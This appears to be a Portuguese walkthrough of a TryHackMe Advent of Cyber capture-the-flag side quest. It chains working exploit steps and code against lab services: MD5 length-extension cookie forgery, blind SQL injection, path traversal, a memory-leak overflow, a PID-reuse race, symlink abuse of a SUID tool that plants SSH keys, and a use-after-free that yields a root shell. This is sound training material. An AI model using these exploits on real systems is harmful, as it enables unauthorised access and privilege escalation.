# Side Quest 7 - Peak 404

Guia da [Side Quest 7: Peak 404](https://tryhackme.com/room/sq7-peak404-hb8ahdfo), do Advent of Cyber 2026. O desafio divide a escalada entre **RED** e **BLUE** e exige troca de dados entre os caminhos. Use uma Kali conectada à VPN do TryHackMe e substitua os endereços pelos exibidos na sua instância.

## Preparação da VPN

Confirme que a interface VPN está ativa e que o Permit Office em `http://IP_DA_LAB_MACHINE:8443/` e a intranet em `:8080` respondem. O Permit Office associa cada caminho ao **IP de origem**, sem criar cookie. Por isso, resgate RED e BLUE a partir de dois IPs VPN distintos. Na instância analisada, dois perfis da própria conta, conectados à região do laboratório, forneceram esses endereços. Confira a rota e o IP de origem antes de resgatar cada permit; depois do resgate, somente as portas daquele caminho se abrem para o respectivo IP.

```bash
export TARGET='IP_DA_LAB_MACHINE'
```

Para fazer os dois caminhos na mesma Kali, os perfis precisam gerar **endereços VPN diferentes** e alcançar a região da máquina. Na execução analisada, o perfil regional principal usou `tun1`; uma cópia temporária de outro perfil emitido para a mesma conta, com credenciais `auth-user-pass` diferentes e a diretiva `remote` apontada ao mesmo servidor regional, obteve outro IP em `tun2`. Inicie esse segundo perfil com `--route-noexec` para não substituir a rota BLUE. Como ambos os túneis anunciavam o mesmo gateway, fixamos o destino da sala em uma tabela separada para os comandos RED executados como root:

```bash
# Ajuste as interfaces, o gateway e a tabela à saída de ip addr/ip route da sua Kali.
sudo ip route replace REDE_DA_LAB/12 via GATEWAY_VPN dev tun1
sudo ip route add "${TARGET}/32" via GATEWAY_VPN dev tun2 table 123
sudo ip rule add uidrange 0-0 lookup 123 priority 1000
ip route get "$TARGET"             # usuário comum: BLUE, tun1
sudo ip route get "$TARGET" uid 0  # root: RED, tun2
```

Se os dois perfis receberem o **mesmo** IP, não os mantenha conectados simultaneamente: a rota de retorno ficará instável. Também é possível trabalhar em dupla, cada pessoa com sua própria VPN. Ao terminar, remova a regra e a rota da tabela 123, desligue o túnel temporário e restaure as rotas anteriores.

## Tarefa 1, pergunta 1 - RED path's base permit flag

### RED: colisão após normalização do nome

Abra a intranet em `:8080` e observe o fluxo de cadastro e login. O formulário de cadastro aceita um ponto Unicode de largura total: `．` (U+FF0E). Cadastre `expedition．lead` com uma senha escolhida para o laboratório. Ao normalizar Unicode, a aplicação transforma esse caractere em `.` e passa a tratar o novo cadastro como `expedition.lead`. A diferença entre a validação do nome no cadastro e seu uso posterior cria a colisão de identidade.

Faça login com as credenciais recém-criadas. Confirme a identidade apresentada pela aplicação e abra o relatório antes restrito. Baixe o PNG fornecido pelo relatório. A imagem continua válida, mas contém dados adicionais **depois do chunk `IEND`**. Extraia essa cauda para recuperar o permit RED:

```python
from pathlib import Path
import sys

data = Path(sys.argv[1]).read_bytes()
assert data.startswith(b"\x89PNG\r\n\x1a\n")
offset = 8

while offset + 12 <= len(data):
    size = int.from_bytes(data[offset:offset + 4], "big")
    kind = data[offset + 4:offset + 8]
    offset += 12 + size  # tamanho, tipo, conteúdo e CRC
    if kind == b"IEND":
        print(data[offset:].decode("utf-8", errors="replace"))
        break
else:
    raise ValueError("Chunk IEND não encontrado")
```

Salve o trecho como `extrair_cauda_png.py` e execute `python3 extrair_cauda_png.py <PNG_DO_RELATORIO>`. Confira o valor `THM{...}` ou o permit correspondente no texto extraído, sem se basear apenas na imagem renderizada.

Resposta: `THM{pea...}`

## Tarefa 1, pergunta 2 - BLUE path's base permit flag

### BLUE: extensão de comprimento no cookie

Entre na mesma intranet com a conta de visitante indicada no relatório de onboarding (`guest` / `summit-guest`) e inspecione o cookie de sessão. Ele tem dois campos separados por ponto:

```text
base64url(payload).MD5(secret || payload)
```

Decodifique o primeiro campo com Base64URL para conferir o payload e guarde os **bytes exatos** usados na assinatura. O segundo campo é o digest hexadecimal. Como o servidor usa MD5 com um segredo prefixado de **16 bytes**, é possível fazer uma *length extension* sem conhecer o segredo. Acrescente `&role=quartermaster` ao payload por meio dessa técnica, preservando o preenchimento MD5 entre o payload original e o sufixo. Ferramentas como `hash_extender` aceitam o payload original, a assinatura, o texto acrescentado e o comprimento do segredo:

```bash
hash_extender --format md5 \
  --data '<PAYLOAD_ORIGINAL>' \
  --signature '<MD5_ORIGINAL>' \
  --append '&role=quartermaster' \
  --secret 16
```

O script [sq7_md5ext.py](scripts/sq7_md5ext.py) reproduz a extensão e testa o comprimento do segredo sem instalar `hash_extender`:

```bash
python3 scripts/sq7_md5ext.py "http://${TARGET}:8080"
```

Use a nova sequência **binária** produzida pela ferramenta, inclusive os bytes de padding, como entrada para Base64URL; não codifique literalmente os escapes `\xNN` que uma ferramenta possa imprimir. Monte o cookie com o novo digest. Ao enviá-lo de volta à intranet, acesse `/quartermaster/permit`. A identidade continua sendo verificada no servidor, mas a autorização da loja lê o último `role` do cookie forjado. A falha está no uso de `MD5(secret || payload)` como assinatura; HMAC não permite essa extensão.

Baixe o PNG do permit BLUE e extraia os bytes após `IEND` com o mesmo procedimento usado no RED. Guarde o permit junto da identificação do lado a que pertence. O texto integral das provas não aparece neste guia.

Resposta: `THM{pea...}`

## Tarefa 1, pergunta 4 - Camp Blue permit flag

### Camp Blue: SQLi e referência do permit

O permit BLUE abre o RoutePlanner em `:9200`. Leia `/docs`. `POST /routes/upload` aceita rotas GPX; um agregador processa os nomes dos waypoints a cada 30 segundos. O campo `<name>` é interpolado em uma consulta SQLite. Uma aspa isolada resulta em `failed`, enquanto uma condição booleana terminada com `-- ` aparece em `/summary` como `indexed` (verdadeira) ou `no match` (falsa):

```xml
<gpx version="1.1">
  <wpt lat="0" lon="0"><name>teste' OR (1=1) -- </name></wpt>
</gpx>
```

Para extrair texto sem depender de erros SQL, teste cada bit de `unicode(substr((CONSULTA),POS,1))`. O agregador considera os **128 waypoints mais recentes** por ciclo; 16 posições × 8 bits cabem em um lote. O script [sq7_blue_sqli.py](scripts/sq7_blue_sqli.py) gera e decodifica esses lotes. Cada `upload` informa um prefixo; aguarde a próxima atualização de `/aggregator` e passe esse prefixo ao `decode`:

```bash
python3 scripts/sq7_blue_sqli.py --base "http://${TARGET}:9200" upload tables 1 16
python3 scripts/sq7_blue_sqli.py --base "http://${TARGET}:9200" decode <PREFIXO>
```

Enumere `sqlite_master` e `pragma_table_info('stations')`. A tabela `stations` contém `station_serial` e `enroll_secret_fragment`. Use uma consulta para o valor, aumentando o deslocamento em blocos de 16 caracteres até completar o segredo hexadecimal de 64 caracteres. Entregue o serial e o segredo ao caminho RED para a matrícula no serviço de sensores.

O RoutePlanner aceita `dir=..` em `/aim/references`, revelando `../permit-l2-blue.png` fora do diretório esperado. O download do arquivo não é direto: `/aim/publish` copia a referência para um boletim público, desde que a solução tenha um HMAC-SHA256 válido. Peça ao caminho RED a chave de mira emitida pelo `sensord` e confira seu fingerprint em `/aim/key`. Assine os **bytes exatos** do JSON compacto enviado no campo `solution`:

```python
import hashlib, hmac, json

solution = json.dumps({"station": 4291, "azimuth_mrad": 1180,
                       "reference": "../permit-l2-blue.png"},
                      separators=(",", ":"))
mac = hmac.new(bytes.fromhex("<CHAVE_DE_MIRA_HEX>"),
               solution.encode(), hashlib.sha256).hexdigest()
print(solution, mac)
```

Envie `solution` e `mac` por formulário a `POST /aim/publish`; siga a URL do boletim retornado e baixe `/reference`. Extraia a cauda do PNG após `IEND` para obter o permit do Camp Blue. Resgate-o no Permit Office a partir do **IP BLUE**. A chave de mira necessária para esta última etapa vem do Camp Red na pergunta 3, que pode ser resolvida em paralelo pelo parceiro.

Resposta: `THM{pea...}`

## Tarefa 1, pergunta 3 - Camp Red permit flag

### Camp Red: protocolo MST1 e matrícula

O permit RED abre o coletor de sensores em `:9100` e a porta administrativa em `:9101`. O banner do coletor fornece bytes para baixar a nota do protocolo e uma captura PCAP. A nota descreve um cabeçalho de 12 bytes, big endian: `MST1`, operação, flags, comprimento do payload, contagem de amostras e serial da estação. A captura mostra amostras de oito bytes: serial (`u16`), canal (`u16`) e valor (`i32`).

Um registro `SUBMIT` (`op=0x02`) com `payload_len=0` e `sample_count=8192` provoca overflow na validação de 16 bits. A resposta inclui 65536 bytes de memória. Monte o cabeçalho com `struct.pack('>4sBBHHH', b'MST1', 2, 0, 0, 8192, serial)`; leia a resposta como **12 bytes de cabeçalho, 4 bytes de comprimento real big endian e o corpo com esse comprimento**. O campo `payload_len` do cabeçalho de resposta não é o tamanho real. Procure `aim-hmac-key/v3` no corpo e recupere os 32 bytes da chave de mira próximos a esse marcador. Confira o prefixo SHA-256 de quatro bytes com o fingerprint informado em `/aim/key` do Camp Blue; entregue essa chave ao caminho BLUE.

O serviço administrativo aceita `ENROLL <serial> <token>` e depois `DIAG`. O serial e o segredo vêm da tabela `stations` do Camp Blue. O token é o primeiro grupo de 32 caracteres hexadecimais de `HMAC-SHA256`, com **chave igual ao texto ASCII do segredo hexadecimal**, mensagem `station-<serial>`:

```python
import hashlib, hmac

serial = "<SERIAL_DO_CAMP_BLUE>"
secret = "<SEGREDO_HEX_DO_CAMP_BLUE>"
token = hmac.new(secret.encode(), f"station-{serial}".encode(),
                 hashlib.sha256).hexdigest()[:32]
print(f"ENROLL {serial} {token}")
```

Envie `ENROLL` por uma conexão TCP a `:9101`, aguarde `OK` e envie `DIAG` na mesma conexão. O diagnóstico entrega um PNG em Base64. Decodifique-o e extraia a cauda após `IEND` para obter o permit do Camp Red. Resgate-o no Permit Office a partir do **IP RED**.

Resposta: `THM{pea...}`

## Tarefa 1, pergunta 6 - High Camp Blue flag (engineer-blue)

### High Camp Blue: chave de assinatura e manutenção

O permit L2 BLUE abre SSH em `:2202` para o usuário inicial informado pelo Permit Office. Leia `~/NOTES.txt` e `/opt/blue-archive/doc/maintctl.7`. O binário antigo `/opt/blue-archive/bin/cfg-sign` contém a chave `cfg-sign/v2`, necessária no caminho RED. Copie-o para a Kali e examine a rotina que monta os 32 bytes: na versão analisada, ela parte do `u32` em `0x4010` combinado por XOR com `0x2709dff9`; a cada byte atualiza um LCG por `v = v * 0x19660d + 0x3c6ef35f` (módulo `2^32`) e aplica XOR entre `rodata[0x2280+i]`, `i*0x3b` e `v>>24`. Confira offsets na sua cópia e valide a chave reconstruída com `cfg-sign --verify` antes de enviá-la ao parceiro. O caminho BLUE, por sua vez, precisa da chave `maint-op/v1` do repositório RED para assinar um pedido ao socket de manutenção.

O serviço `maintctl` aceita `MAINT-RUN <pid> <mac>` em `/run/maintctl/maintctl.sock`. O MAC é HMAC-SHA256 sobre `MAINT-RUN <pid>`, sem newline, com os 32 bytes da chave de manutenção. Ele verifica também o PID do processo que se conecta; somente um PID que ele atribuiu a um `maint-helper` é autorizado. O audit log `/var/log/maintctl.audit` registra esse PID. Como a verificação usa apenas o **número** e não a identidade do processo, a reciclagem rápida de PIDs permite que outro processo obtenha o mesmo número enquanto a autorização do helper ainda está válida. Na execução analisada, cerca de **4096 forks em menos de dois segundos** alcançaram o PID auditado.

Deixe sua chave pública SSH em `/opt/blue-archive/incoming/operator.pub` antes de executar a manutenção: o hook a instala na conta `engineer-blue`. Copie para o host BLUE o código [sq7_maint_pid_race.c](scripts/sq7_maint_pid_race.c). Ele observa novos registros por `inotify`, calcula o HMAC para o PID recém-autorizado, cria processos até reciclar esse PID e faz somente o filho com o PID correspondente chamar o socket UNIX. Forneça a chave `maint-op/v1` recuperada no caminho RED como **64 caracteres hexadecimais** na linha de comando; nenhuma chave está embutida no código:

```bash
cc -O2 -Wall -Wextra -o /tmp/sq7_maint_pid_race sq7_maint_pid_race.c -lcrypto
/tmp/sq7_maint_pid_race '<64_HEX_DA_CHAVE_MAINT_OP>'
```

Inicie o programa antes da próxima criação do helper e confirme no retorno `MATCH` que `MAINT-RUN` foi aceito. Então acesse `engineer-blue` com a chave privada correspondente à pública instalada e procure o PNG da prova. A chave `maint-op/v1` necessária nesta etapa vem do High Camp Red na pergunta 5; avance em dupla ou retome esta etapa depois de recuperá-la. A flag completa permanece fora deste guia.

Resposta: `THM{pea...}`

## Tarefa 1, pergunta 5 - High Camp Red flag (engineer-red)

### High Camp Red: cache de template por symlink

O permit L2 RED abre SSH em `:2201` para o usuário inicial informado pelo Permit Office. Em `/opt/red-operator-kit/maint-tools.git`, há um *pack* Git órfão sem índice. Copie-o para uma pasta temporária e use `git index-pack` para recuperar os objetos; um commit antigo contém `keys/maint-op.key`. Entregue os 32 bytes dessa chave ao caminho BLUE.

Para chegar a `engineer-red`, use a chave `cfg-sign/v2` recebida do BLUE. O diretório `/var/lib/sensor/templates` é gravável pelo grupo da conta inicial. Crie ali um template `<nome>.pub` cujo conteúdo é sua chave pública SSH. Em seguida, crie `<nome>.pub.norm` como symlink para `/home/engineer-red/.ssh/authorized_keys`. Calcule HMAC-SHA256, com os **bytes** de `cfg-sign/v2` como chave, sobre o caminho absoluto do template, e grave um bundle de importação:

```text
#!include /var/lib/sensor/templates/<nome>.pub sig=<HMAC_HEX>
```

Rode `sensorctl --import /tmp/<bundle>` na conta inicial. O binário SUID escreve o cache `.norm` seguindo o symlink, o que instala sua chave pública no `authorized_keys` de `engineer-red`. Entre via SSH com sua chave privada, leia o PNG no diretório pessoal da conta e extraia a cauda depois de `IEND` para obter a flag de High Camp RED. Remova o template e o symlink temporários após a leitura.

Resposta: `THM{pea...}`

## Tarefa 1, pergunta 7 - Summit flag

### Cume

Depois de obter `engineer-red` e `engineer-blue`, analise o serviço Key Lock **na própria máquina High Camp**. As duas contas compartilham `/tmp` e o relógio `time.monotonic_ns()` do host. O slot RED atende em `127.0.0.1:9400`; o BLUE, em `127.0.0.1:9401`. Transfira os quatro scripts [scheduler](scripts/sq7_keylock_schedule.py), [TURN e leitura do vazamento](scripts/sq7_keylock_turn.py), [NOTE BLUE](scripts/sq7_keylock_blue_note.py) e [ABORT final RED](scripts/sq7_keylock_final_abort.py) para um diretório acessível por ambas as contas, preservando a subpasta `scripts/`. Todos os comandos abaixo rodam **no High Camp**, em sessões SSH distintas, a partir do diretório pai de `scripts/`. Antes de cada rodada, remova somente o arquivo de deadline daquela rodada, inicie os processos, espere **todos** imprimirem `ARMED` e então publique o deadline. Os exemplos usam 6 segundos de preparo:

```bash
python3 scripts/sq7_keylock_schedule.py --file /tmp/sq7_turn_at_ns --delay 6
```

O Key Lock exige que os dois `TURN summit` cheguem na mesma janela de **12 ms**. Uma rodada de reconhecimento pode reproduzir a abertura normal: em RED, rode `python3 scripts/sq7_keylock_turn.py 9400 summit --deadline-file /tmp/sq7_turn_at_ns`; em BLUE, rode o mesmo comando com porta `9401`. Depois de ambos ficarem armados, agende `/tmp/sq7_turn_at_ns` com o comando acima. Inspecione a política `standard` de modo `0755` e as respostas dos dois slots. Para a exploração, execute as rodadas seguintes na ordem indicada, usando um novo arquivo de deadline a cada uma.

A análise de `keylockd` revela um *use after free* em um objeto de `malloc(0x50)`: após chegar ao estado `BOTH`, o daemon dorme cerca de **4 ms** antes de voltar a usar o objeto. Nesse intervalo, o `ABORT` do parceiro libera o objeto; `NOTE` no **mesmo socket e thread** o realoca. Cada corrida precisa de **dois TURN simultâneos**, RED e BLUE, para atingir `BOTH` antes do ABORT/NOTE em um terceiro socket. Primeiro obtenha a base PIE com uma `NOTE` de 48 bytes. Em sessões separadas, rode os três processos e, quando todos mostrarem `ARMED`, agende `/tmp/sq7_pie_at_ns`:

```bash
# RED, em engineer-red
python3 scripts/sq7_keylock_turn.py 9400 leak --leak-size 48 --deadline-file /tmp/sq7_pie_at_ns

# BLUE, em engineer-blue: segundo TURN, no mesmo deadline
python3 scripts/sq7_keylock_turn.py 9401 leak --deadline-file /tmp/sq7_pie_at_ns

# BLUE, em outra sessão engineer-blue: ABORT e NOTE no mesmo socket
python3 scripts/sq7_keylock_blue_note.py --size 48 --offset-ns 2000000 \
  --deadline-file /tmp/sq7_pie_at_ns

# Em outra sessão do High Camp, depois de todos estarem armados
python3 scripts/sq7_keylock_schedule.py --file /tmp/sq7_pie_at_ns --delay 6
```

Os dois `TURN leak` chegam no instante marcado; o segundo processo BLUE envia `ABORT` e `NOTE` de 48 bytes 2 ms depois. O script RED localiza os seis bytes vazados após o marcador e calcula `PIE_BASE = LEAK_PTR - 0x5be0`. Se o marcador não aparecer, repita com um novo deadline; a corrida depende de escalonamento.

**Só então** faça o vazamento do bloco heap H3. Remova qualquer `/tmp/sq7_fake_policy_hex` antigo para que o handler BLUE não prossiga antes da hora. Execute:

```bash
# RED, em engineer-red
python3 scripts/sq7_keylock_turn.py 9400 leak --leak-size 32 --deadline-file /tmp/sq7_heap_at_ns

# BLUE, em engineer-blue: segundo TURN, no mesmo deadline
python3 scripts/sq7_keylock_turn.py 9401 leak --deadline-file /tmp/sq7_heap_at_ns

# BLUE, em outra sessão engineer-blue: mantenha esta sessão aberta
python3 scripts/sq7_keylock_blue_note.py --size 32 --offset-ns 1000000 \
  --deadline-file /tmp/sq7_heap_at_ns --policy-file /tmp/sq7_fake_policy_hex

# Depois de todos estarem armados
python3 scripts/sq7_keylock_schedule.py --file /tmp/sq7_heap_at_ns --delay 6
```

O RED calcula `H3_POLICY_ADDR = LEAK_PTR - 0x38`. Guarde o endereço **da execução atual** e mantenha o processo BLUE aberto, esperando a política falsa. Não rode outra `NOTE` de vazamento depois desta etapa, pois ela pode liberar ou substituir o bloco H3.

Monte a política de 32 bytes com os ponteiros relativos à PIE vazada. O modo `0o4755` é o objetivo; os demais campos reproduzem o layout observado no binário. Crie `/tmp/sq7_fake_policy_hex` **só após** calcular os endereços da execução atual, para liberar a sessão BLUE que está esperando. Ela envia `NOTE 00` e depois `NOTE <hex>` no mesmo socket, realocando o bloco H3 com a política falsa:

```bash
python3 - <<'PY'
from pathlib import Path
import os
import struct

pie = int('<PIE_BASE_HEX>', 16)
policy = struct.pack('<QIII4xQ', pie + 0x40c9, 0, 0, 0o4755, pie + 0x4169)
assert len(policy) == 32
destination = Path('/tmp/sq7_fake_policy_hex')
temporary = destination.with_name(destination.name + '.tmp')
temporary.write_text(policy.hex() + '\n', encoding='ascii')
os.replace(temporary, destination)
PY
```

Na última rodada, RED e BLUE enviam `TURN summit` no deadline e outro socket RED envia `ABORT` seguido de `NOTE` de **56 bytes** 1 ms depois. O ABORT e NOTE devem estar no mesmo socket RED. O script RED monta um objeto TURN falso com magic `0x4b45594c4f434b32`, estado `BOTH`, `name_ptr = PIE_BASE + 0x40c9` e ponteiro de política igual a `H3_POLICY_ADDR`. Inicie os três comandos, espere todos imprimirem `ARMED` e agende `/tmp/sq7_final_at_ns`:

```bash
# BLUE, em engineer-blue
python3 scripts/sq7_keylock_turn.py 9401 summit --deadline-file /tmp/sq7_final_at_ns

# RED, em engineer-red: primeiro TURN
python3 scripts/sq7_keylock_turn.py 9400 summit --deadline-file /tmp/sq7_final_at_ns

# RED, em outra sessão engineer-red: ABORT e NOTE no mesmo socket
python3 scripts/sq7_keylock_final_abort.py --pie '<PIE_BASE_HEX>' \
  --h3 '<H3_POLICY_ADDR_HEX>' --deadline-file /tmp/sq7_final_at_ns

# Depois de todos estarem armados
python3 scripts/sq7_keylock_schedule.py --file /tmp/sq7_final_at_ns --delay 6
```

Confirme que `/usr/local/bin/beacon-release` recebeu modo `4755` com `stat -c '%a %U:%G %n' /usr/local/bin/beacon-release`. Esse binário assume UID/GID 0 e executa `bash -p` lendo comandos de stdin. A partir da Kali, com a chave de `engineer-red`, a invocação abaixo executa `id` e procura a prova na cauda de `/root/flag5.png`. O texto da flag fica fora do guia; para uma extração exata, localize o fim de `IEND` como nos PNGs anteriores:

```bash
printf 'id\ntail -c 120 /root/flag5.png | strings\n' | \
  ssh -i <CHAVE_PRIVADA_RED> -p 2201 -o IdentitiesOnly=yes \
  engineer-red@<HOST_HIGH_CAMP> '/usr/local/bin/beacon-release'
```

A cauda de `/root/flag5.png` contém a prova do cume.

Resposta: `THM{pea...}`

## Arquivos auxiliares

O extrator `extrair_cauda_png.py` é o trecho Python da seção RED; salve-o localmente para reutilizá-lo nos demais PNGs. Os scripts publicados para esta missão são:

- [sq7_md5ext.py](scripts/sq7_md5ext.py) - reproduz a extensão de comprimento MD5 do cookie BLUE.
- [sq7_blue_sqli.py](scripts/sq7_blue_sqli.py) - gera os lotes GPX e decodifica o resultado da SQLi.
- [sq7_maint_pid_race.c](scripts/sq7_maint_pid_race.c) - testa a reciclagem do PID autorizado pelo `maintctl`.
- [sq7_keylock_schedule.py](scripts/sq7_keylock_schedule.py) - publica o instante comum das rodadas Key Lock.
- [sq7_keylock_turn.py](scripts/sq7_keylock_turn.py) - envia `TURN` e lê o vazamento.
- [sq7_keylock_blue_note.py](scripts/sq7_keylock_blue_note.py) - envia `ABORT` e `NOTE` pelo socket BLUE.
- [sq7_keylock_final_abort.py](scripts/sq7_keylock_final_abort.py) - envia o objeto falso pelo socket RED na rodada final.

[Voltar às Side Quests de 2026](README.md)
